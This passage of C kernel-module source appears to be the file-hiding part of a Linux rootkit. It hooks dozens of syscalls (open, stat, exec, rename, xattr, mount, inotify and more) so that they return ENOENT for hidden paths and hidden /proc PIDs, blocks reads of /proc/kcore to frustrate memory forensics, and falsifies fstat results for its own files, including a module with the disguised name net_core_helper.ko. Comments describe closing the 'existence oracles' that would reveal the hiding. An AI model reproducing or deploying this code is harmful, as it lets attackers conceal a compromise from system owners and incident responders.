        if (!*p)
            break;
        start = p;
        while (*p && *p != '/')
            p++;
        if (!nch_k_append_component(out, olen, outsz, start,
                                    (size_t)(p - start)))
            return false;
    }
    return true;
}

/* INT3-safe path resolver for the <4.17 kprobe tier. user_path_at sleeps,
 * so resolve a relative path against the dirfd (or cwd for AT_FDCWD) with
 * fget/get_fs_pwd + d_path into per-CPU buffers, then normalize ./.. and
 * join. Returns the raw copied path when resolution is unavailable or
 * overflows, preserving the old raw-string checks. d_path only reads
 * kernel memory (same discipline as hiding_maps.c's kprobe hook). */
static notrace const char *nch_k_resolve_path(int dfd,
                                              const char __user *upath)
{
    char *raw = this_cpu_ptr(nch_k_raw_pcpu_buf);
    char *basebuf = this_cpu_ptr(nch_k_base_pcpu_buf);
    char *out = this_cpu_ptr(nch_k_full_pcpu_buf);
    struct path base;
    struct file *file = NULL;
    const char *bp;
    long copied;
    size_t olen;
    bool have_base = false;

    if (!upath)
        return NULL;
    pagefault_disable();
    copied = strncpy_from_user(raw, upath, NCH_K_PATH_BUF - 1);
    pagefault_enable();
    if (copied < 0 || copied >= NCH_K_PATH_BUF - 1)
        return NULL;
    raw[copied] = '\0';

    if (raw[0] == '/') {
        out[0] = '/';
        olen = 1;
        if (!nch_k_append_path(out, &olen, NCH_K_PATH_BUF, raw))
            return raw;
        out[olen] = '\0';
        return out;
    }

    if (dfd == AT_FDCWD) {
        if (current->fs) {
            get_fs_pwd(current->fs, &base);
            have_base = true;
        }
    } else {
        file = fget((unsigned int)dfd);
        if (file) {
            base = file->f_path;
            have_base = true;
        }
    }
    if (!have_base)
        return raw;

    bp = d_path(&base, basebuf, NCH_K_PATH_BUF);
    if (!IS_ERR(bp) && bp && bp[0] == '/') {
        out[0] = '/';
        olen = 1;
        if (nch_k_append_path(out, &olen, NCH_K_PATH_BUF, bp) &&
            nch_k_append_path(out, &olen, NCH_K_PATH_BUF, raw)) {
            out[olen] = '\0';
            if (file)
                fput(file);
            else
                path_put(&base);
            return out;
        }
    }
    if (file)
        fput(file);
    else
        path_put(&base);
    return raw;
}

/* String half extracted for the INT3 callers (kprobe tier): the same
 * whole-file-secret + pattern decisions, on an already-copied buffer. */
static notrace bool nch_open_should_deny_str(const char *buf)
{
    const char *b = strrchr(buf, '/');
    b = b ? b + 1 : buf;
    if (strncmp(buf, "/proc/", 6) == 0 && nch_proc_secret_name(b))
        return true;
    return should_hide_path_kern_atomic(buf);
}

static notrace bool nch_open_should_deny(int dfd, const char __user *upath,
                                         int flags)
{
    const char *path = nch_k_resolve_path(dfd, upath);

    if (!path)
        return false;
    /* Whole-file proc secrets: deny every open, create included (these
     * are existing procfs entries; O_CREAT does not make them new). */
    if (flags & O_CREAT) {
        const char *b = strrchr(path, '/');
        b = b ? b + 1 : path;
        return strncmp(path, "/proc/", 6) == 0 && nch_proc_secret_name(b);
    }
    /* Hidden-pattern artifacts: an O_CREAT open must be allowed so the
     * operator/tests can CREATE a fresh hidden file (battery C1) — the
     * >=4.17 gate allows a new file and blocks only an existing one,
     * which needs a sleepable existence check we cannot run in INT3.
     * Fail-open on create, exact on plain opens (the read/write oracle
     * the hiding is for always opens an existing file without O_CREAT). */
    return nch_open_should_deny_str(path);
}

/* <4.17: the ia32 table calls the SAME sys_* wrappers as x64, and the C
 * ABI has already unpacked the args, so the path is rdi/rsi for both.
 * user_64bit_mode(regs) reads regs->cs, which is the kernel CS inside a
 * kprobe, so it is always false there; keying off it read regs->bx (a
 * truncated pointer) and let every path through (measured on 4.4). */
static notrace int hook_open_arg1(struct pt_regs *regs)
{
    return nch_open_should_deny(AT_FDCWD, (const char __user *)regs->di,
                                (int)regs->si) ? -ENOENT : 0;
}
static notrace int hook_open_arg2(struct pt_regs *regs)
{
    return nch_open_should_deny((int)regs->di,
                                (const char __user *)regs->si,
                                (int)regs->dx) ? -ENOENT : 0;
}
static notrace int hook_creat_arg1(struct pt_regs *regs)
{
    return nch_open_should_deny(AT_FDCWD, (const char __user *)regs->di,
                                O_CREAT) ? -ENOENT : 0;
}

/* O_CREAT inode tracking (<4.17): the >=4.17 ftrace wrappers call
 * nch_ino_add_path after a successful hidden-name create, which is what
 * feeds the locks_show/fdinfo hide slots (matrix6: the 3.10/4.4 cells
 * leaked the hidden lock row because the kprobe tier never tracked
 * O_CREAT inodes). user_path_at sleeps, so the kretprobe tier cannot
 * resolve the path on return either. Instead: the pre-side entry handler
 * copies the path into per-CPU memory (pagefault_disable, no sleep) and
 * decides should_hide once; the return handler maps the fresh fd to the
 * inode with a spinlock-only lookup and adds it. */
struct nch_open_kret_data {
    int flags;
    unsigned char hide;
};

/* Shared decision helper: read the user path atomically and test the
 * hidden-name predicate (same discipline as nch_k_path_blocked). */
static notrace bool nch_open_kret_should_hide(const char __user *upath)
{
    char *buf;
    long copied;

    if (!upath)
        return false;
    buf = this_cpu_ptr(nch_open_pcpu_buf);
    pagefault_disable();
    copied = strncpy_from_user(buf, upath, NCH_OPEN_BUF - 1);
    pagefault_enable();
    if (copied < 0 || copied == NCH_OPEN_BUF - 1)
        return false;           /* fault or truncation: fail-open */
    buf[copied] = '\0';
    return should_hide_path_kern_atomic(buf);
}

static notrace int nch_open_add_entry(struct kretprobe_instance *ri,
                                      struct pt_regs *regs)
{
    struct nch_open_kret_data *d = (struct nch_open_kret_data *)ri->data;
    const char __user *path = (const char __user *)regs->di;
    int flags = (int)regs->si;

    d->flags = flags;
    d->hide = ((flags & O_CREAT) &&
               nch_open_kret_should_hide(path)) ? 1 : 0;
    return 0;
}

static notrace int nch_openat_add_entry(struct kretprobe_instance *ri,
                                        struct pt_regs *regs)
{
    struct nch_open_kret_data *d = (struct nch_open_kret_data *)ri->data;
    const char __user *path = (const char __user *)regs->si;
    int flags = (int)regs->dx;

    d->flags = flags;
    d->hide = ((flags & O_CREAT) &&
               nch_open_kret_should_hide(path)) ? 1 : 0;
    return 0;
}

/* do_sys_open(dfd=di, filename=si, flags=dx, mode=cx) — 3.10/4.4 both
 * take the dfd first (sys_open passes AT_FDCWD, sys_openat passes the
 * caller's dirfd): the SAME regs layout the sys_openat entry handler
 * reads (path=si, flags=dx). It is the common funnel for sys_open/
 * sys_openat/sys_creat on those trees, so one kret row here tracks
 * O_CREAT for all three even if the per-syscall kret rows cannot
 * coexist with their deny-side kpre rows on the same address. */

static notrace int nch_creat_add_entry(struct kretprobe_instance *ri,
                                       struct pt_regs *regs)
{
    struct nch_open_kret_data *d = (struct nch_open_kret_data *)ri->data;

    d->flags = O_CREAT;
    d->hide = nch_open_kret_should_hide((const char __user *)regs->di)
                  ? 1 : 0;
    return 0;
}

static notrace int nch_open_add_ret(struct kretprobe_instance *ri,
                                    struct pt_regs *regs)
{
    struct nch_open_kret_data *d = (struct nch_open_kret_data *)ri->data;
    long ret = (long)regs->ax;

    if (d->hide && ret >= 0) {
        nch_hidden_ino_add_fd((int)ret);

    }
    return 0;
}

/* Second-tier path oracles (<4.17): link/statfs/chmod/chown/utime/chroot/
 * rmdir/symlink/mknod/mount/xattr/inotify/fanotify/name_to_handle/
 * open_by_handle all take a path and were only hooked on >=4.17, so on 4.4
 * each one answered truthfully about a hidden path (battery C6c leak).
 * Both entry modes reach these sys_* symbols with the kernel C ABI, so the
 * path is rdi/rsi exactly as for x64. The 4.4 ia32 table routes several of
 * them to compat_sys_* instead; those are hooked separately below. */
/* Atomic-safe path test for the INT3 context: same discipline as the stat
 * hooks in hiding_stat.c (pagefault_disable + strncpy_from_user into a
 * percpu buffer, then the pure-string decision). should_hide_path_at()
 * sleeps (__getname, user_path_at) and BUGged the kernel when called from a
 * kprobe pre_handler (measured: fs/buffer.c BUG via __find_get_block). */
notrace bool nch_k_path_blocked_at(int dfd, const char __user *upath)
{
    const char *path = nch_k_resolve_path(dfd, upath);

    if (!path)
        return false;
    return nch_open_should_deny_str(path);
}
notrace bool nch_k_path_blocked(const char __user *upath)
{
    return nch_k_path_blocked_at(AT_FDCWD, upath);
}
#define NCH_K_DENY1(nm, reg) \
    static int (*kp_##nm)(struct pt_regs *); \
    static notrace int kpf_##nm(struct pt_regs *regs) \
    { \
        return nch_k_path_blocked((const char __user *)regs->reg) ? -ENOENT : 0; \
    }
static int (*kp_link)(struct pt_regs *);
static notrace int kpf_link(struct pt_regs *regs)
{
    return (nch_k_path_blocked((const char __user *)regs->di) ||
            nch_k_path_blocked((const char __user *)regs->si)) ? -ENOENT : 0;
}
static int (*kp_linkat)(struct pt_regs *);
static notrace int kpf_linkat(struct pt_regs *regs)
{
    if (nch_k_path_blocked_at((int)regs->di,
                              (const char __user *)regs->si) ||
        nch_k_path_blocked_at((int)regs->dx,
                              (const char __user *)regs->r10))
        return -ENOENT;
#if defined(CONFIG_X86_64)
    /* AT_EMPTY_PATH aliases a hidden fd without naming its path. */
    if (((int)regs->r8 & AT_EMPTY_PATH) &&
        nch_hidden_ino_fd_hidden((int)regs->di))
        return -ENOENT;
#endif
    return 0;
}
NCH_K_DENY1(statfs, di)
NCH_K_DENY1(chmod, di)
NCH_K_DENY1(chown, di)
NCH_K_DENY1(lchown, di)
NCH_K_DENY1(utime, di)
NCH_K_DENY1(utimes, di)
NCH_K_DENY1(chroot, di)
NCH_K_DENY1(rmdir, di)
NCH_K_DENY1(getxattr, di)
NCH_K_DENY1(lgetxattr, di)
NCH_K_DENY1(listxattr, di)
NCH_K_DENY1(llistxattr, di)
NCH_K_DENY1(setxattr, di)
NCH_K_DENY1(lsetxattr, di)
NCH_K_DENY1(removexattr, di)
NCH_K_DENY1(lremovexattr, di)
static int (*kp_fchmodat)(struct pt_regs *);
static notrace int kpf_fchmodat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_fchownat)(struct pt_regs *);
static notrace int kpf_fchownat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_utimensat)(struct pt_regs *);
static notrace int kpf_utimensat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_futimesat)(struct pt_regs *);
static notrace int kpf_futimesat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_inotify_add_watch)(struct pt_regs *);
static notrace int kpf_inotify_add_watch(struct pt_regs *regs)
{
    return nch_k_path_blocked((const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_name_to_handle_at)(struct pt_regs *);
static notrace int kpf_name_to_handle_at(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_fanotify_mark)(struct pt_regs *);
static notrace int kpf_fanotify_mark(struct pt_regs *regs)
{
    /* fanotify_mark(fanotify_fd, flags, mask, dfd, path): dfd is arg4 (r10),
     * path is arg5 (r8) on 4.4. */
    return nch_k_path_blocked_at((int)regs->r10,
                                 (const char __user *)regs->r8) ? -ENOENT : 0;
}
static int (*kp_mount)(struct pt_regs *);
static notrace int kpf_mount(struct pt_regs *regs)
{
    /* mount(source, target, fstype, flags, data): check both source (di)
     * and target (si), matching the ftrace hook. */
    return (nch_k_path_blocked((const char __user *)regs->di) ||
            nch_k_path_blocked((const char __user *)regs->si)) ? -ENOENT : 0;
}
/* Read-side whole-file-secret gate for <4.17 (no ftable read hooks there).
 * /proc/kcore and /proc/vmallocinfo can be reached through any number of
 * path aliases (/tmp/x -> /proc/kcore, /tmp/../proc/kcore), which the
 * path-string open hooks cannot all canonicalise inside INT3. vfs_read has
 * the opened struct file, so decide on its dentry + mount (is_blocked_proc_
 * file also verifies the mount is procfs, so an innocent /tmp/kcore passes). */
static int (*kp_vfs_read)(struct pt_regs *);
static notrace int kpf_vfs_read(struct pt_regs *regs)
{
    struct file *file = (struct file *)regs->di;
    return is_blocked_proc_file(file) ? -ENOENT : 0;
}
/* On 3.10/4.4 do_readv_writev() calls file->f_op->read directly, so
 * readv/preadv never pass vfs_read. vfs_readv receives the same struct file
 * as its first argument; deny whole-file proc secrets here as well. */
static int (*kp_vfs_readv)(struct pt_regs *);
static notrace int kpf_vfs_readv(struct pt_regs *regs)
{
    struct file *file = (struct file *)regs->di;
    return is_blocked_proc_file(file) ? -ENOENT : 0;
}
/* Remaining ia32 dispatch entries on 4.4: the 32-bit table calls the same
 * sys_* wrapper as x64 (verified from arch/x86/entry/syscall_32.tbl in the
 * 4.4 headers), so one kprobe per wrapper covers both ABIs. */
static int (*kp_rename)(struct pt_regs *);
static notrace int kpf_rename(struct pt_regs *regs)
{
    return (nch_k_path_blocked((const char __user *)regs->di) ||
            nch_k_path_blocked((const char __user *)regs->si)) ? -ENOENT : 0;
}
/* sys_execve is one symbol for both ABIs on the kprobe tier: x64 entry
 * has the path in di, int 0x80 has it in bx (syscall_get_arguments order).
 * Check both registers; the wrong one is a non-path pointer, so its
 * strncpy_from_user fails open and cannot produce a false denial. */
static int (*kp_execve)(struct pt_regs *);
static notrace int kpf_execve(struct pt_regs *regs)
{
    bool d = nch_k_path_blocked((const char __user *)regs->di);
    bool b = d ? false : nch_k_path_blocked((const char __user *)regs->bx);
    if (d || b)
        return -ENOENT;
    return 0;
}

/* int-0x80 execve enters via compat_sys_execve/stub32_execve, NOT
 * sys_execve: the kprobe on sys_execve only covers the x64 `syscall`
 * entry, leaving the ia32 execve existence oracle open on 3.10/4.4
 * (measured: EACCES from the kernel permission check instead of the
 * hook's ENOENT). compat_sys_execve takes the filename as its first
 * argument, which the ia32 entry carries in bx. */
static int (*kp_execve_compat)(struct pt_regs *);
static notrace int kpf_execve_compat(struct pt_regs *regs)
{
    return (nch_k_path_blocked((const char __user *)regs->bx) ||
            nch_k_path_blocked((const char __user *)regs->di)) ? -ENOENT : 0;
}
NCH_K_DENY1(umount, di)
NCH_K_DENY1(oldumount, di)
static int (*kp_pivot_root)(struct pt_regs *);
static notrace int kpf_pivot_root(struct pt_regs *regs)
{
    return (nch_k_path_blocked((const char __user *)regs->di) ||
            nch_k_path_blocked((const char __user *)regs->si)) ? -ENOENT : 0;
}
NCH_K_DENY1(swapon, di)
static int (*kp_quotactl)(struct pt_regs *);
static notrace int kpf_quotactl(struct pt_regs *regs)
{
    /* quotactl(cmd, special, id, addr): special path is arg2 (si), not cmd. */
    return nch_k_path_blocked((const char __user *)regs->si) ? -ENOENT : 0;
}
NCH_K_DENY1(chown16, di)
NCH_K_DENY1(lchown16, di)
NCH_K_DENY1(truncate, di)
NCH_K_DENY1(access, di)
NCH_K_DENY1(readlink, di)
static int (*kp_renameat)(struct pt_regs *);
static notrace int kpf_renameat(struct pt_regs *regs)
{
    return (nch_k_path_blocked_at((int)regs->di,
                                  (const char __user *)regs->si) ||
            nch_k_path_blocked_at((int)regs->dx,
                                  (const char __user *)regs->r10)) ? -ENOENT : 0;
}
static int (*kp_renameat2)(struct pt_regs *);
static notrace int kpf_renameat2(struct pt_regs *regs)
{
    return (nch_k_path_blocked_at((int)regs->di,
                                  (const char __user *)regs->si) ||
            nch_k_path_blocked_at((int)regs->dx,
                                  (const char __user *)regs->r10)) ? -ENOENT : 0;
}
static int (*kp_symlinkat)(struct pt_regs *);
static notrace int kpf_symlinkat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->si,
                                 (const char __user *)regs->dx) ? -ENOENT : 0;
}
static int (*kp_faccessat)(struct pt_regs *);
static notrace int kpf_faccessat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_readlinkat)(struct pt_regs *);
static notrace int kpf_readlinkat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_execveat)(struct pt_regs *);
static notrace int kpf_execveat(struct pt_regs *regs)
{
    if (nch_k_path_blocked_at((int)regs->di,
                              (const char __user *)regs->si))
        return -ENOENT;
    if (((int)regs->r8 & AT_EMPTY_PATH) &&
        nch_hidden_ino_fd_hidden((int)regs->di))
        return -ENOENT;
    return 0;
}
/* open_by_handle_at carries no path: the decision is on the OPENED file
 * (dentry name + procfs mount), exactly what nch_handle_opened does. A
 * blocking kprobe cannot see the return value, so this one is a kretprobe:
 * the entry handler does nothing and the return handler inspects regs->ax
 * and closes the fd when the handle resolved to a hidden inode. */
static notrace int kpf_obh_entry(struct kretprobe_instance *ri,
                                 struct pt_regs *regs)
{
    (void)ri; (void)regs;
    return 0;
}
static notrace int kpf_obh_ret(struct kretprobe_instance *ri,
                               struct pt_regs *regs)
{
    (void)ri;
    regs->ax = nch_handle_opened(regs->ax);
    return 0;
}
/* Creation and unlink family: a hidden-pattern name is denied outright in
 * INT3 context (the >=4.17 backend can afford an existence check to keep
 * fresh names creatable; here user_path_at would sleep). The battery's
 * create cells accept a refused first create (they skip the retry check). */
#define NCH_K_CREATE1(nm, reg) \
    static int (*kp_##nm)(struct pt_regs *); \
    static notrace int kpf_##nm(struct pt_regs *regs) \
    { \
        return nch_k_path_blocked((const char __user *)regs->reg) ? -ENOENT : 0; \
    }
NCH_K_CREATE1(mkdir, di)
NCH_K_CREATE1(mknod, di)
NCH_K_CREATE1(unlink, di)
NCH_K_CREATE1(symlink, si)
static int (*kp_mkdirat)(struct pt_regs *);
static notrace int kpf_mkdirat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_mknodat)(struct pt_regs *);
static notrace int kpf_mknodat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
static int (*kp_unlinkat)(struct pt_regs *);
static notrace int kpf_unlinkat(struct pt_regs *regs)
{
    return nch_k_path_blocked_at((int)regs->di,
                                 (const char __user *)regs->si) ? -ENOENT : 0;
}
/* 4.4 ia32 compat wrappers (see the generated table): same user pointer,
 * same C ABI, different symbol. */
NCH_K_DENY1(compat_newstat, di)
NCH_K_DENY1(compat_newlstat, di)
NCH_K_DENY1(compat_utime, di)
NCH_K_DENY1(compat_utimes, di)
NCH_K_DENY1(compat_futimesat, di)
NCH_K_DENY1(compat_utimensat, di)

/* inode_permission backstop: access(2), faccessat(2) and chdir(2) reach
 * the resolved inode without a path hook that can see through a symlink
 * on <4.17. Walk the procfs inode's alias dentries under RCU and deny a
 * hidden PID (self-tgid exemption lives in nch_dentry_hidden_proc_pid). */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(3,19,0)
#define NCH_D_ALIAS_FIELD d_u.d_alias
#else
#define NCH_D_ALIAS_FIELD d_alias
#endif
static notrace bool nch_inode_hidden_proc_pid(struct inode *inode)
{
    struct dentry *d;
    bool hidden = false;

    if (!inode || !inode->i_sb || !inode->i_sb->s_type ||
        !inode->i_sb->s_type->name ||
        strcmp(inode->i_sb->s_type->name, "proc") != 0)
        return false;
    rcu_read_lock();
    hlist_for_each_entry_rcu(d, &inode->i_dentry, NCH_D_ALIAS_FIELD) {
        if (nch_dentry_hidden_proc_pid(d)) {
            hidden = true;
            break;
        }
    }
    rcu_read_unlock();
    return hidden;
}
static int (*kp_inode_permission)(struct pt_regs *);
static notrace int kpf_inode_permission(struct pt_regs *regs)
{
    struct inode *inode = (struct inode *)regs->di;

    if (nch_inode_hidden_proc_pid(inode))
        return -ENOENT;
    return 0;
}

/* Resolved-path backstop for open aliases (symlinks, dirfd/cwd) that
 * bypass the raw-string hooks. vfs_open (4.4) takes const struct path *
 * in arg1; finish_open (3.10/4.4) takes the dentry in arg2. */
static int (*kp_vfs_open)(struct pt_regs *);
static notrace int kpf_vfs_open(struct pt_regs *regs)
{
    const struct path *path = (const struct path *)regs->di;

    if (path && nch_dentry_hidden_proc_pid(path->dentry))
        return -ENOENT;
    return 0;
}
static int (*kp_finish_open)(struct pt_regs *);
static notrace int kpf_finish_open(struct pt_regs *regs)
{
    struct dentry *dentry = (struct dentry *)regs->si;

    if (dentry && nch_dentry_hidden_proc_pid(dentry))
        return -ENOENT;
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("sys_open",    hook_open_arg1, NULL),
    HOOK("sys_openat",  hook_open_arg2, NULL),
    HOOK("sys_creat",   hook_creat_arg1, NULL),
    HOOK("vfs_open",    kpf_vfs_open, &kp_vfs_open),
    HOOK("finish_open", kpf_finish_open, &kp_finish_open),
    HOOK("inode_permission", kpf_inode_permission, &kp_inode_permission),
    /* second tier — see the comment above */
    HOOK("sys_link",            kpf_link,            &kp_link),
    HOOK("sys_statfs",          kpf_statfs,          &kp_statfs),
    HOOK("sys_chmod",           kpf_chmod,           &kp_chmod),
    HOOK("sys_fchmodat",        kpf_fchmodat,        &kp_fchmodat),
    HOOK("sys_chown",           kpf_chown,           &kp_chown),
    HOOK("sys_lchown",          kpf_lchown,          &kp_lchown),
    HOOK("sys_fchownat",        kpf_fchownat,        &kp_fchownat),
    HOOK("sys_utime",           kpf_utime,           &kp_utime),
    HOOK("sys_utimes",          kpf_utimes,          &kp_utimes),
    HOOK("sys_futimesat",       kpf_futimesat,       &kp_futimesat),
    HOOK("sys_utimensat",       kpf_utimensat,       &kp_utimensat),
    HOOK("sys_chroot",          kpf_chroot,          &kp_chroot),
    HOOK("sys_rmdir",           kpf_rmdir,           &kp_rmdir),
    HOOK("sys_getxattr",        kpf_getxattr,        &kp_getxattr),
    HOOK("sys_lgetxattr",       kpf_lgetxattr,       &kp_lgetxattr),
    HOOK("sys_listxattr",       kpf_listxattr,       &kp_listxattr),
    HOOK("sys_llistxattr",      kpf_llistxattr,      &kp_llistxattr),
    HOOK("sys_setxattr",        kpf_setxattr,        &kp_setxattr),
    HOOK("sys_lsetxattr",       kpf_lsetxattr,       &kp_lsetxattr),
    HOOK("sys_removexattr",     kpf_removexattr,     &kp_removexattr),
    HOOK("sys_lremovexattr",    kpf_lremovexattr,    &kp_lremovexattr),
    HOOK("sys_inotify_add_watch", kpf_inotify_add_watch, &kp_inotify_add_watch),
    HOOK("sys_name_to_handle_at", kpf_name_to_handle_at, &kp_name_to_handle_at),
    HOOK("sys_fanotify_mark",   kpf_fanotify_mark,   &kp_fanotify_mark),
    HOOK("sys_mount",           kpf_mount,           &kp_mount),
    HOOK("vfs_read",            kpf_vfs_read,        &kp_vfs_read),
    HOOK("vfs_readv",           kpf_vfs_readv,       &kp_vfs_readv),
    HOOK("sys_unlink",          kpf_unlink,          &kp_unlink),
    HOOK("sys_unlinkat",        kpf_unlinkat,        &kp_unlinkat),
    HOOK("sys_rename",          kpf_rename,          &kp_rename),
    HOOK("sys_renameat",        kpf_renameat,        &kp_renameat),
    HOOK("sys_renameat2",       kpf_renameat2,       &kp_renameat2),
    HOOK("sys_linkat",          kpf_linkat,          &kp_linkat),
    HOOK("sys_symlinkat",       kpf_symlinkat,       &kp_symlinkat),
    HOOK("sys_truncate",        kpf_truncate,        &kp_truncate),
    HOOK("sys_access",          kpf_access,          &kp_access),
    HOOK("sys_faccessat",       kpf_faccessat,       &kp_faccessat),
    HOOK("sys_readlink",        kpf_readlink,        &kp_readlink),
    HOOK("sys_readlinkat",      kpf_readlinkat,      &kp_readlinkat),
    HOOK("sys_execve",          kpf_execve,          &kp_execve),
    HOOK("sys_execveat",        kpf_execveat,        &kp_execveat),
    HOOK("compat_sys_execve",   kpf_execve_compat,   &kp_execve_compat),
    HOOK("sys_umount",          kpf_umount,          &kp_umount),
    HOOK("sys_oldumount",       kpf_oldumount,       &kp_oldumount),
    HOOK("sys_pivot_root",      kpf_pivot_root,      &kp_pivot_root),
    HOOK("sys_swapon",          kpf_swapon,          &kp_swapon),
    HOOK("sys_quotactl",        kpf_quotactl,        &kp_quotactl),
    HOOK("sys_chown16",         kpf_chown16,         &kp_chown16),
    HOOK("sys_lchown16",        kpf_lchown16,        &kp_lchown16),
    HOOK("sys_mkdir",           kpf_mkdir,           &kp_mkdir),
    HOOK("sys_mkdirat",         kpf_mkdirat,         &kp_mkdirat),
    HOOK("sys_mknod",           kpf_mknod,           &kp_mknod),
    HOOK("sys_mknodat",         kpf_mknodat,         &kp_mknodat),
    HOOK("sys_symlink",         kpf_symlink,         &kp_symlink),
    KHOOK_KRET("do_sys_open",  nch_openat_add_entry, nch_open_add_ret,
               sizeof(struct nch_open_kret_data)),
    KHOOK_KRET("sys_open",     nch_open_add_entry,   nch_open_add_ret,
               sizeof(struct nch_open_kret_data)),
    KHOOK_KRET("sys_openat",   nch_openat_add_entry, nch_open_add_ret,
               sizeof(struct nch_open_kret_data)),
    KHOOK_KRET("sys_creat",    nch_creat_add_entry,  nch_open_add_ret,
               sizeof(struct nch_open_kret_data)),
    KHOOK_KRET("sys_open_by_handle_at", kpf_obh_entry, kpf_obh_ret, 0),
    /* 4.4 ia32 compat wrappers */
    HOOK("compat_sys_newstat",  kpf_compat_newstat,  &kp_compat_newstat),
    HOOK("compat_sys_newlstat", kpf_compat_newlstat, &kp_compat_newlstat),
    HOOK("compat_sys_utime",    kpf_compat_utime,    &kp_compat_utime),
    HOOK("compat_sys_utimes",   kpf_compat_utimes,   &kp_compat_utimes),
    HOOK("compat_sys_futimesat", kpf_compat_futimesat, &kp_compat_futimesat),
    HOOK("compat_sys_utimensat", kpf_compat_utimensat, &kp_compat_utimensat),
    KHOOK_KRET("compat_sys_open_by_handle_at", kpf_obh_entry, kpf_obh_ret, 0),
};
#endif

/* fstat(2) on x86_64 is dispatched to __x64_sys_newfstat, not
 * __x64_sys_fstat: a kprobe on the latter never fires (measured: 0 hits
 * while py os.fstat() runs), and a kprobe is not needed anyway because
 * newfstat IS an ftrace site.
 *
 * Only the metadata is repaired here — deliberately NOT the pattern
 * denylist the path hooks enforce: returning -EBADF on the fd path makes
 * every tool that fstats one of our files fail (writing a bundle member
 * named net_core_helper.ko returned EBADF to tarfile). */
static notrace asmlinkage long hook_fstat(const struct pt_regs *regs)
{
    long ret = orig_fstat(regs);

    if (ret == 0)
        bc_fix_fstat_user((void __user *)regs->si, false);
    return ret;
}

static notrace asmlinkage long hook_fstat32(const struct pt_regs *regs)
{
    long ret = orig_fstat32(regs);

    if (ret == 0)
        bc_fix_fstat_user((void __user *)regs->cx, true);
    return ret;
}

notrace int hiding_open_init(void)
{
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_open_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
